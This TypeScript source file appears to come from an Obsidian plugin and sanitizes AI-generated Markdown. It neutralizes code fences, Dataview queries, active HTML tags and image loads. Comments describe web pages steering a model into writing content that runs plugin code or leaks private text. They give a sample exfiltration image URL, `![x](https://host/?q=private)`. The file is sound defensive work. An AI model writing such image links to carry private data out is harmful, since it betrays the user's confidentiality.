import { wikimediaThumbnail } from "../core/image-candidates";
import { youtubeVideoId } from "../core/video-embeds";
import { webUrlsIn } from "../core/web-sources";

/**
 * Code block languages that only display: highlighted code, plain text, or a mermaid chart (checked by the intake). Any other
 * language may be one a plugin runs or queries (Dataview, JS Engine, Templater, Buttons, Meta Bind, …), so it becomes `text`.
 */
const DISPLAY_FENCE_LANGUAGES = new Set([
  "text",
  "txt",
  "plain",
  "plaintext",
  "md",
  "markdown",
  "mermaid",
  "json",
  "yaml",
  "yml",
  "toml",
  "ini",
  "xml",
  "html",
  "css",
  "scss",
  "js",
  "javascript",
  "jsx",
  "ts",
  "typescript",
  "tsx",
  "python",
  "py",
  "bash",
  "sh",
  "shell",
  "zsh",
  "console",
  "powershell",
  "sql",
  "csv",
  "diff",
  "c",
  "cpp",
  "csharp",
  "cs",
  "java",
  "kotlin",
  "go",
  "rust",
  "ruby",
  "php",
  "swift",
  "r"
]);
/**
 * A code block fence line, also inside a blockquote, callout or list item and at any indent, with the rest of the line (its
 * info string, if any). An opening whose language is not in DISPLAY_FENCE_LANGUAGES keeps its prefix and fence and becomes
 * `text`.
 */
const FENCE_LINE = /^((?:[ \t]*>|[ \t]*(?:[-*+]|\d{1,9}[.)])[ \t]+)*[ \t]*)(`{3,}|~{3,})(.*)$/gm;
/**
 * The only info strings kept: a display language as the first word, after ASCII spaces only (any other leading space,
 * such as a no-break space, is not trusted to be read the same way by every plugin).
 */
const DISPLAY_INFO = /^[ \t]*\{?[ \t]*([A-Za-z0-9+#.-]+)(?=$|[ \t}])/;
/**
 * A backtick run followed (after any spaces, line breaks or `>` container marks) by `=` or `$=`: it may open an inline
 * Dataview query or script, so it always gets a zero-width space before the `=`. No exception, not even a setext `===`
 * line under a line ending in a backtick (that one then reads as text, not a heading).
 */
const INLINE_QUERY = /(`+)([\s>]*)(?=\$?=)/g;
/**
 * Inline HTML tags that only format text. Only bare ones stay HTML: with any attribute (style, background, …) they are text.
 * Not `<code>`: Dataview runs a code element whose text starts with `=` or `$=`, however it was written.
 */
const PLAIN_HTML_TAGS = new Set([
  "b",
  "br",
  "del",
  "details",
  "em",
  "i",
  "kbd",
  "mark",
  "s",
  "small",
  "span",
  "strong",
  "sub",
  "summary",
  "sup",
  "u"
]);
/** Tags that load, embed, run or style something: written as text wherever they appear, before the formatting rule. */
const ACTIVE_HTML =
  /<(\/?)(script|iframe|frame|frameset|object|embed|img|picture|source|video|audio|svg|math|style|link|meta|base|form|input|button|textarea|select|template|portal)\b/gi;
/** A raw HTML tag start, open or close, and its end when the tag is bare (`<sup>`, `</sup>`, `<br />`). */
const HTML_TAG = /<(\/?)([A-Za-z][A-Za-z0-9-]*)(?=[\s/>]|$)(\s*\/?>)?/g;
/** A link tag with only an `href` to a web or mail address, as the inline link guard writes it (`<a href="url">`). */
const PLAIN_LINK_TAG = /^<a href="(?:https?|mailto):[^"<>\s]*">/i;
/** Every line end a JavaScript `$`/`.` sees other than "\n" and "\r\n". */
const TOPIC_LINE_ENDS = /\r(?!\n)|[\u0085\u2028\u2029]/g;
/**
 * A topic card's line ends as neutralizeAiMarkdown reads them ("\r\n" kept), for a step that must see the same lines
 * before it (the mermaid safety check).
 */
export const topicLineEnds = (text: string): string => text.replace(TOPIC_LINE_ENDS, "\n");
/** A `![[…]]` embed. */
const WIKI_EMBED = /!\[\[([^\]\n]*)\]\]/g;
/** A Markdown image start `![` (not a wiki embed), with the backslashes before it. */
const IMAGE_START = /(\\*)!\[(?!\[)/g;

/**
 * A wiki embed stays only for a vault target (no `:` or `//`); any other becomes a link. Unless `webImages`, no Markdown
 * image stays an image either: its `!` is escaped, so it reads as `!` and a link and loads nothing.
 */
function neutralizeImages(text: string, webImages: boolean): string {
  const embeds = text.replace(WIKI_EMBED, (match, inner: string) => {
    const [target, ...alias] = inner.split("|");
    return /:|^\s*\/\//.test(target) ? `[${alias.join("|") || target.trim()}](${target.trim()})` : match;
  });
  return webImages
    ? embeds
    : embeds.replace(IMAGE_START, (match, slashes: string) => (slashes.length % 2 ? match : `${slashes}\\![`));
}

/**
 * Web pages can steer what the model writes, and AI output is plain Markdown in the note, so nothing in it may run when
 * Obsidian shows it: a code block in a language that is not display-only becomes a plain text block, an inline Dataview
 * query or script (`= …`, `$= …`) gets a zero-width space after its backtick, raw HTML other than a bare formatting tag (so
 * any tag with a style or other attribute) and Templater tags are written as text, and a wiki embed of a web address
 * becomes a link. A Markdown image is written as `!` and a link, except for a `topicCard`: its research embeds web
 * pictures and videos on purpose (such a URL can still carry text to its host), its links may be `<a href="url">` (web
 * or mail address, no other attribute) and `</a>`, and its text-only `<` is `<` and a zero-width space. Every rule applies to every line, inside
 * code too: no fence or code span state is tracked, so none can be confused. Idempotent.
 */
export function neutralizeAiMarkdown(text: string, options: { topicCard?: boolean } = {}): string {
  const topicCard = options.topicCard === true;
  // A topic card's `<` that would open a tag gets a zero-width space after it instead of becoming `&lt;`: no tag starts
  // that way, and it still reads as `<` inside a code block, where `&lt;` would show as it is (code samples, fetched full text).
  const lt = topicCard ? "<\u200b" : "&lt;";
  return neutralizeImages(
    text
      // Every character a JavaScript `$`/`.` treats as a line end becomes "\n", so a fence line is read whole; a topic card
      // keeps its "\r\n" (`.` stops at its "\r" too).
      .replace(topicCard ? TOPIC_LINE_ENDS : /\r\n?|[\u0085\u2028\u2029]/g, "\n")
      .replace(FENCE_LINE, (line, prefix: string, fence: string, info: string) => {
        // A closing fence has no info string; a backtick line whose info string holds a backtick is inline code.
        if (/^[ \t]*$/.test(info) || (fence.startsWith("`") && info.includes("`"))) return line;
        const language = DISPLAY_INFO.exec(info)?.[1]?.toLowerCase();
        return language && DISPLAY_FENCE_LANGUAGES.has(language) ? line : `${prefix}${fence}text`;
      })
      .replace(INLINE_QUERY, "$1$2\u200b")
      .replace(ACTIVE_HTML, `${lt}$1$2`)
      .replace(HTML_TAG, (tag, _close: string, name: string, end: string | undefined, at: number, all: string) => {
        const lower = name.toLowerCase();
        if (end !== undefined && PLAIN_HTML_TAGS.has(lower)) return tag;
        if (topicCard && lower === "a" && (end !== undefined || PLAIN_LINK_TAG.test(all.slice(at)))) return tag;
        return `${lt}${tag.slice(1)}`;
      })
      .replace(/<%/g, `${lt}%`),
    topicCard
  );
}

/** One complete tag at a position: its name, then attributes only as `name`, `name="…"` or `name='…'` (no `<` or `>` in a value). */
const TAG_AT = /<\/?[A-Za-z][A-Za-z0-9-]*(?:\s+[^\s"'<>=/]+(?:=(?:"[^"<>]*"|'[^'<>]*'))?)*\s*\/?>/y;
const BARE_OPEN = /<([A-Za-z][A-Za-z0-9-]*) *\/?>/y;
const BARE_CLOSE = /<\/([A-Za-z][A-Za-z0-9-]*) *>/y;
const LINK_OPEN = /<a href="(?:https?|mailto):[^"<>\s]*">/iy;
const AUTOLINK = /<(?:https?|mailto):[^\s"'<>\\]*>/iy;
/** An angle-bracket link destination `](<my note.md>)`: no `<`, quote, `=`, backtick or backslash inside. */
const ANGLE_DESTINATION = /<((?:https?|mailto):[^<>"'`\n]*|[^<>"'=`\\\n]+)>(?=\)|\s+["'])/iy;
const ACTIVE_NAME = new RegExp(ACTIVE_HTML.source, "i");
/** The `<` of every tag start: a letter, `/`, `!` or `?` follows. */
const TAG_START = /<(?=[A-Za-z/!?])/g;

function matchAt(pattern: RegExp, text: string, at: number): RegExpExecArray | null {
  pattern.lastIndex = at;
  return pattern.exec(text);
}

/** Every complete tag in `text`, each `<` read alone (an inner tag inside a broken outer one counts, a truncated one never). */
function completeTags(text: string): string[] {
  const tags: string[] = [];
  for (const start of text.matchAll(TAG_START)) {
    const tag = matchAt(TAG_AT, text, start.index ?? 0);
    if (tag) tags.push(tag[0]);
  }
  return tags;
}

/** True when the `<` at `at` opens a form that may stay as HTML (see guardGivenMedia). */
function keepsTag(text: string, at: number, given: ReadonlySet<string>, old: string | undefined): boolean {
  // A bare closing tag of any name carries no attribute and loads nothing.
  if (matchAt(BARE_CLOSE, text, at)) return true;
  const open = matchAt(BARE_OPEN, text, at);
  if (open && PLAIN_HTML_TAGS.has(open[1].toLowerCase())) return true;
  if (matchAt(LINK_OPEN, text, at) || matchAt(AUTOLINK, text, at)) return true;
  const tag = matchAt(TAG_AT, text, at)?.[0];
  if (tag && (given.has(tag) || old?.includes(tag))) return true;
  const destination = text.slice(at - 2, at) === "](" ? matchAt(ANGLE_DESTINATION, text, at) : null;
  return !!destination && !ACTIVE_NAME.test(`<${destination[1].trim()}`);
}
/**
 * The one picture form that may stay, as a whitelist: `![alt](dest)` or `![alt](dest "title")` on one line, ASCII spaces only
 * as separators and none right after `(`. Alt and title hold no bracket, backslash, backtick, `<`, `>`, line break or control
 * character; dest is one run of visible characters (no whitespace, control character, backslash, backtick, `<` or `>`) with
 * its parentheses balanced one level deep, or `<…>` with the same limits but ASCII spaces allowed. Anything else that starts
 * with `![` is written as text, so no other parser reading is ever relied on.
 */
const INLINE_IMAGE =
  /!\[([^\][\\`<>\p{Cc}\u2028\u2029]{0,500})\]\((<(?:[^\s<>\\`\p{Cc}]| ){1,1000}>|(?:[^()\s\\`<>\p{Cc}]|\([^()\s\\`<>\p{Cc}]*\))+)(?: +(?:"[^"\][\\`<>\p{Cc}\u2028\u2029]*"|'[^'\][\\`<>\p{Cc}\u2028\u2029]*'))? *\)/uy;
/** Any `![`, with the backslashes before it (the wiki-embed case is decided by the guard itself). */
const ANY_IMAGE_START = /(\\*)!\[/g;
/** A complete `![[target]]` embed: no bracket, backslash (but the table form `\|`), backtick, `<` or line break inside. */
const WIKI_AT = /!\[\[(?:[^\][\\`<\p{Cc}\u2028\u2029]|\\\|)*\]\]/uy;
/** A character that a parser may read as something else inside an address (escape, code span, tag, entity). */
const AMBIGUOUS = /[\\`<]|&(?:#\w+|\w+);/;

/** The clean inline image that starts at `at` (a `!`): its text and its address without `<>`; null when it is not one. */
function inlineImageAt(text: string, at: number): { construct: string; address: string } | null {
  INLINE_IMAGE.lastIndex = at;
  const image = INLINE_IMAGE.exec(text);
  if (!image) return null;
  const angled = image[2].startsWith("<");
  const address = angled ? image[2].slice(1, -1) : image[2];
  // A `<…>` address with a space is a vault name only: no web address, however it is written.
  if (angled && address.includes(" ") && (!vaultAddress(address) || address.includes("//"))) return null;
  return AMBIGUOUS.test(address) ? null : { construct: image[0], address: address.trim() };
}

/** True when `part` is in `text` at a place a backslash does not escape (an escaped `\![x](u)` is not the live `![x](u)`). */
function hasLive(text: string, part: string): boolean {
  for (let at = text.indexOf(part); at >= 0; at = text.indexOf(part, at + 1)) {
    let slashes = 0;
    while (text[at - 1 - slashes] === "\\") slashes++;
    if (slashes % 2 === 0) return true;
  }
  return false;
}

/**
 * What the program itself gave an AI run to read, as the set `guardGivenMedia` trusts. `typed` is text the user wrote (their
 * words, the task, the addresses a search returned): every web address in it counts. `notes` is text an AI may have written
 * (a card's note, a reference document, a chat file): an address counts only where it is already a live picture there, so a
 * picture an earlier run wrote as text (`\![x](url)`) or a plain link is never promoted back. A Wikimedia thumbnail form of
 * each address and every picture tag written as such are in the set too. Never pass text a model wrote in this run (a reply,
 * condensed findings).
 */
export function mediaGiven(
  typed: readonly (string | undefined)[],
  notes: readonly (string | undefined)[] = []
): Set<string> {
  const given = new Set<string>();
  const add = (url: string): void => {
    given.add(url);
    given.add(wikimediaThumbnail(url));
  };
  for (const text of typed) {
    if (!text) continue;
    for (const url of webUrlsIn(text)) add(url);
    for (const tag of completeTags(text)) given.add(tag);
  }
  for (const text of notes) {
    if (!text) continue;
    for (const match of text.matchAll(ANY_IMAGE_START)) {
      if (match[1].length % 2) continue;
      const image = inlineImageAt(text, (match.index ?? 0) + match[1].length);
      if (image) add(image.address);
    }
    for (const tag of completeTags(text)) given.add(tag);
  }
  return given;
}

/** The only host whose picture address stays without being given: its request log is not readable by a page's author. */
function plainWikimedia(address: string): boolean {
  if (/[?#@&\\\s]/.test(address)) return false;
  try {
    const url = new URL(address);
    return (
      url.protocol === "https:" &&
      url.hostname === "upload.wikimedia.org" &&
      url.port === "" &&
      !url.username &&
      !url.password
    );
  } catch {
    return false;
  }
}

/** A vault picture: no scheme, not `//host`, no entity or backslash (either could write a `:` or a second slash). */
const vaultAddress = (address: string): boolean => !/[:\\]|&[#\w]+;|^\s*(?:\/\/|&)/.test(address);

/** A picture address that may load: a vault picture, a given address, a YouTube address or a plain Wikimedia path. */
const allowedAddress = (address: string, given: ReadonlySet<string>): boolean =>
  vaultAddress(address) || given.has(address) || youtubeVideoId(address) !== null || plainWikimedia(address);

/**
 * AI Markdown that may load a picture when Obsidian shows it can carry text to a host the page's author reads
 * (`![x](https://host/?q=private)`). In a run that held private documents, a web picture stays a picture only when it is a
 * clean inline image (see INLINE_IMAGE) and its exact address is in `given`, or it is a YouTube address, or a plain
 * `https://upload.wikimedia.org/` path; a vault picture stays. Every other `![` (also a reference-style, multi-line, `![[a] b](…)`
 * or entity-encoded one) is written `\![`, a web wiki embed becomes a link, and every other HTML tag but a bare formatting tag or a plain link (`<img …>`, `<span style=…>`) that is not in
 * `given` verbatim gets a zero-width space after its `<`. `old`, when set, is the text an edit starts from: a live picture, embed
 * or tag written there already (and, for a form this parser does not read, its whole paragraph and every definition line) stays.
 */
export function guardGivenMedia(text: string, given: ReadonlySet<string>, old?: string): string {
  const allowed = (address: string): boolean => allowedAddress(address, given);
  return text
    .replace(WIKI_EMBED, (match, inner: string) => {
      const [target, ...alias] = inner.split("|");
      return /:|^\s*\/\//.test(target) && !(old && hasLive(old, match))
        ? `[${alias.join("|") || target.trim()}](${target.trim()})`
        : match;
    })
    .replace(ANY_IMAGE_START, (match, slashes: string, at: number, whole: string) => {
      if (slashes.length % 2) return match;
      const start = at + slashes.length;
      WIKI_AT.lastIndex = start;
      const embed = WIKI_AT.exec(whole);
      if (embed && !/[([:]/.test(whole[start + embed[0].length] ?? "")) return match;
      const image = inlineImageAt(whole, start);
      let keep: boolean;
      if (image) keep = allowed(image.address) || (!!old && hasLive(old, image.construct));
      else {
        const reference = old ? matchAt(REFERENCE_IMAGE, whole, start) : null;
        const after = whole[start + (reference?.[0].length ?? 0)];
        // A reference picture of the user's stays when it is verbatim in `old` (a definition an edit adds is written as text by
        // `guardEditedRange`); every other form only when its whole paragraph is verbatim in `old`.
        keep =
          !!old &&
          (reference && !(reference[2] === undefined && (after === "(" || after === "["))
            ? hasLive(old, reference[0])
            : paragraphsOf(old).includes(paragraphAt(whole, start)));
      }
      return keep ? match : `${slashes}\\![`;
    })
    .replace(TAG_START, (_start, at: number, whole: string) => (keepsTag(whole, at, given, old) ? "<" : "<\u200b"));
}

/** A reference-style picture: full `![a][r]`, collapsed `![r][]` or shortcut `![r]`; its labels hold no bracket, backslash, backtick, `<`, `>` or control character. */
const REFERENCE_IMAGE = /!\[([^\][\\`<>\p{Cc}]*)\](?:\[([^\][\\`<>\p{Cc}]*)\])?/uy;
const BLANK_LINE = /\n[ \t]*\n/;

/** The paragraphs of `text`: runs of whole lines between blank lines. */
const paragraphsOf = (text: string): string[] => text.split(new RegExp(BLANK_LINE, "g"));

/** The paragraph of `text` that holds `at`. */
function paragraphAt(text: string, at: number): string {
  let start = 0;
  for (const gap of text.slice(0, at).matchAll(new RegExp(BLANK_LINE, "g"))) start = (gap.index ?? 0) + gap[0].length;
  const stop = new RegExp(BLANK_LINE, "g");
  stop.lastIndex = at;
  const end = stop.exec(text);
  return text.slice(start, end ? end.index : text.length);
}

/** True when `text` holds a `![` that is not a clean inline picture or a clean `![[…]]` embed: only such a start can use a link definition. */
function hasReferenceCapablePicture(text: string): boolean {
  for (const match of text.matchAll(ANY_IMAGE_START)) {
    if (match[1].length % 2) continue;
    const start = (match.index ?? 0) + match[1].length;
    WIKI_AT.lastIndex = start;
    const embed = WIKI_AT.exec(text);
    if (embed && !/[([:]/.test(text[start + embed[0].length] ?? "")) continue;
    if (!inlineImageAt(text, start)) return true;
  }
  return false;
}

/** Every `]:` of a paragraph written `]\:`, but a footnote definition `[^name]:` at a line start. */
const breakDefinitions = (paragraph: string): string =>
  paragraph
    .split("\n")
    .map(line => {
      const footnote = /^\[\^[A-Za-z0-9_-]+\]:/.exec(line)?.[0] ?? "";
      return footnote + line.slice(footnote.length).replace(/\]:/g, "]\\:");
    })
    .join("\n");

/**
 * An edit of a user's file: only the paragraphs the edit touches (`from` to `to` in `next`, the text after the edit) are judged
 * by {@link guardGivenMedia} with `old` the text before it, so everything else the user wrote stays byte-identical, whatever form
 * it has. A reference definition `[r]: address` the edit adds, for an address that may not load, is written `\[r]:` so a picture
 * of the file that uses it loads nothing new.
 */
export function guardEditedRange(
  next: string,
  from: number,
  to: number,
  given: ReadonlySet<string>,
  old: string
): string {
  // The paragraph starts after the last blank line before the edit and ends at the first one after it.
  let start = 0;
  for (const gap of next.slice(0, from).matchAll(/\n[ \t]*\n/g)) start = (gap.index ?? 0) + gap[0].length;
  const blank = /\n[ \t]*\n/g;
  blank.lastIndex = to;
  const stop = blank.exec(next);
  const end = stop ? stop.index : next.length;
  const window = next.slice(start, end);
  let guarded = guardGivenMedia(window, given, old);
  // A link definition can give a reference-style picture its address, so when the new text has such a picture start, every
  // paragraph this edit touches that is not verbatim in `old` has its `]:` written `]\:` (no label or address is read).
  if (hasReferenceCapablePicture(next.slice(0, start) + guarded + next.slice(end))) {
    const oldParagraphs = new Set(paragraphsOf(old));
    guarded = guarded
      .split(new RegExp(`(${BLANK_LINE.source})`))
      .map((part, index) => (index % 2 || oldParagraphs.has(part) ? part : breakDefinitions(part)))
      .join("");
  }
  return next.slice(0, start) + guarded + next.slice(end);
}
